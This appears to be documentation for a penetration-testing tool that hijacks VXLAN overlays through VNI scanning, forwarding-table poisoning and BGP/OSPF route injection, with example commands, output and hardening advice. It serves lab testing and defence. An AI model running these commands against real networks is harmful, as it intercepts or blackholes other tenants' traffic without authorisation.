# VXLAN overlay hijacking

VXLAN ([RFC 7348](https://datatracker.ietf.org/doc/html/rfc7348)) stretches an
L2 segment across an IP fabric by wrapping Ethernet frames in **UDP/4789**, keyed
by a 24-bit **VNI**. It is everywhere — data-centre fabrics, VMware NSX, site-to-site
overlays — and in its common **flood-and-learn** mode it has no control plane and
no authentication. A VTEP decapsulates *any* well-formed frame for a VNI it
serves **without checking the outer source IP**, and learns `{inner MAC → outer
VTEP IP}` straight from that data plane. So if you can reach a VTEP's underlay IP
and you know (or can guess) a live VNI, you can:

- **put frames onto the overlay** as if you were a legitimate tenant host, and
- **poison the VTEP's forwarding table** so overlay traffic floods to *you*.

That is a data-plane foothold on the stretched segment. From there, the endgame
is the one Routopsy already does on any flat L2: **join the routing protocol
running across the overlay and inject a more-specific** to steal traffic. This
chains the two.

> **Background.** The data-plane technique is from Shu-Hao Tung's *From Spoofing
> to Tunnelling* (Black Hat USA 2025 / DEF CON 33 / HITCON 2025) and
> [CVE-2025-6443](https://nvd.nist.gov/vuln/detail/CVE-2025-6443). Tung leaves
> "join OSPF/BGP across the hijacked overlay" as manual future work — that part
> is Routopsy's existing engine. See [Resources](Resources).

## The attack chain

| Step | Mode | What it does |
|---|---|---|
| **1. Scan** | `--vxlan-scan` | Enumerate which VNIs a target VTEP serves; leak overlay host IP/MACs. |
| **2. Inject** | `--vxlan-inject` | Prove an L3 foothold on the overlay (encapsulated ICMP), poison the victim FDB, and capture flooded traffic. |
| **3. Route** | `--vxlan-connect` | Create a kernel VTEP on the overlay so the normal `--scan`/`--attack` engine can peer OSPF/BGP over it and inject a route. |

All three are **self-contained** modes driven over raw sockets — they need only
`--interface` (the underlay device) and root. None of them touches the DRP
`--scan`/`--attack` engine until step 3 hands off to it.

---

## 1. Scan — find live VNIs

A flood-and-learn VTEP answers a broadcast ARP for a host on a VNI it serves. So
Routopsy sweeps VNIs with a **VXLAN-encapsulated ARP probe** and watches for a
reply, which also leaks the responding overlay IP and MAC:

```bash
sudo .venv/bin/python main.py --interface eth0 \
     --vxlan-scan 192.0.2.50 --vxlan-overlay 10.123.123.0/24 --vxlan-vni 1-100,5000
```
```
[+] VNI 5000 live on 192.0.2.50:4789
    overlay host 10.123.123.1 is-at 02:aa:bb:cc:dd:01
```

- `--vxlan-overlay` is the subnet you expect behind the VTEP. Routopsy ARPs for
  likely hosts in it (typically the `.1` gateway/SVI) — without it, a VTEP may
  decap your frame but have nobody to answer, so replies are far less likely.
- `--vxlan-vni` takes a single VNI, a range, or a comma list (`5000`,
  `1-100,9000-9003`). Default `1-100`.
- `--vxlan-port` probes both **4789** (IANA) and **8472** (the old Linux default)
  unless you narrow it.

> The probe forces a **unicast** inner source MAC (`02:…`). A random MAC can land
> on the multicast bit, and real VTEPs (Linux, RouterOS, hardware) drop
> multicast-source ARP and never reply — an early version missed live VNIs for
> exactly this reason.

## 2. Inject — foothold, FDB poison, capture

Once a VNI is known, `--vxlan-inject` works that single overlay (pass one
`--vxlan-vni`):

```bash
# Prove reachability: encapsulated ICMP echo to the overlay gateway, capture the reply.
sudo .venv/bin/python main.py --interface eth0 --vxlan-inject 192.0.2.50 \
     --vxlan-vni 5000 --vxlan-reach 10.123.123.1

# Poison the FDB (announce a victim's inner MAC as ours) and listen for what floods in.
sudo .venv/bin/python main.py --interface eth0 --vxlan-inject 192.0.2.50 \
     --vxlan-vni 5000 --vxlan-overlay 10.123.123.0/24 \
     --vxlan-poison 02:de:ad:be:ef:66 --vxlan-listen 30
```

- **`--vxlan-reach <ip>`** encapsulates an ICMP echo to an overlay IP and
  captures the reply — a clean L3 proof that you're on the segment. Defaults to
  the first host of `--vxlan-overlay`.
- **`--vxlan-poison <mac>`** announces that inner MAC as living behind *your*
  underlay IP, so the victim VTEP learns `MAC → you` and floods its traffic to
  you. Use a real victim host MAC, or `ff:ff:ff:ff:ff:ff` to pull
  broadcast/unknown-unicast.
- **`--vxlan-listen <secs>`** passively captures the frames that then flood to
  you.

## 3. Route — peer a protocol across the overlay and inject

The foothold above is L2/L3 reachability. To actually **hijack routing**,
Routopsy gives the OS a *real* kernel VXLAN interface on the overlay, then lets
its normal weaponised FRR engine peer over it with **no engine changes** — the
engine runs `--net=host`, so a kernel VTEP on the host is just another interface
to it.

```bash
# Create a kernel VTEP joined to VNI 5000, with an overlay IP.
sudo .venv/bin/python main.py --interface eth0 --vxlan-connect 192.0.2.50 \
     --vxlan-vni 5000 --vxlan-local-ip 10.123.123.66/24
```
```
[+]vxlan5000 is up with 10.123.123.66/24
[+]Now peer a routing protocol over the overlay, e.g.:
      sudo PYTHONPATH=$PWD python main.py --scan --attack --protocol ospf \
           --interface vxlan5000 --target <overlay-neighbour> --inject <prefix>
```

Then attack the overlay neighbour exactly like any flat segment — the kernel
VTEP's name (`vxlan5000`) is your `--interface`:

```bash
# e.g. inject a more-specific over BGP to the overlay peer:
sudo PYTHONPATH=$PWD python main.py --scan --attack --protocol bgp \
     --interface vxlan5000 --target 10.123.123.1 --asn 65001 --inject 10.66.66.0/24

# tear the kernel VTEP back down when finished:
sudo .venv/bin/python main.py --vxlan-connect 192.0.2.50 --vxlan-vni 5000 --vxlan-disconnect
```

### Two caveats worth knowing

- **Bare metal only.** Creating a kernel VXLAN netdev **hard-hangs some virtio
  VMs** — it locks up both Debian and Kali guests under the lab hypervisor we
  tested. Run `--vxlan-connect` from a physical host (a laptop, a Pi on the
  segment). The data-plane `--vxlan-scan`/`--vxlan-inject` modes don't create a
  netdev and work fine from a VM.
- **Pick the protocol to match the victim.** Against a VTEP that **bridges**
  decapsulated traffic (e.g. MikroTik/RouterOS, which puts the VXLAN netdev in a
  bridge), the device forwards your OSPF *multicast* hellos onto the bridge and
  even learns your MAC — but does **not** hand that bridged multicast up to its
  own OSPF process. **Unicast protocols sail through, so use BGP against such a
  victim.** OSPF-over-VXLAN is reliable between Linux/FRR VTEPs (see the lab).
  Also note **RouterOS 7.20+ needs an explicit BGP instance** before a
  connection (`/routing/bgp/instance/add …` then `/routing/bgp/connection add
  instance=…`) — the old instance-less v7 syntax errors with *missing instance*.

## Practice

The **[VXLAN overlay lab](Playground#containerlab-labs-drp)**
(`playground/containerlab/vxlan/`) stands up two FRR VTEPs stretching VNI 5000
over an IP underlay with **OSPF riding the overlay**, a client behind one VTEP
and a "DC" host behind the other — exactly the site-to-site-overlay scenario
this track attacks. It proves the overlay, the FDB MAC-learning (no source
check), the OSPF adjacency across the tunnel, and end-to-end reachability.

## Hardening

- **Don't run flood-and-learn VXLAN on an untrusted underlay.** The whole attack
  rests on any host that can reach the VTEP's underlay IP being able to inject
  for a VNI. Keep the underlay on a dedicated, access-controlled transport.
- **Authenticate / control the tunnel.** Move to an **EVPN** control plane
  (BGP-signalled MAC/IP learning) instead of data-plane flood-and-learn, so a
  VTEP won't accept frames from an unknown peer, and filter UDP/4789 to known
  VTEPs.
- **Protect the overlay routing like any other.** OSPF/BGP running across the
  overlay is only as safe as its authentication — use protocol auth (and see
  [Auth Cracking](Auth-Cracking) for why weak keys don't help). A more-specific
  injected over the overlay wins longest-prefix-match just like on bare metal.

---

> Only test overlays and networks you are authorised to. FDB poisoning and route
> injection intercept and can blackhole live tenant traffic. See
> [Resources](Resources) for the VXLAN background and prior research.
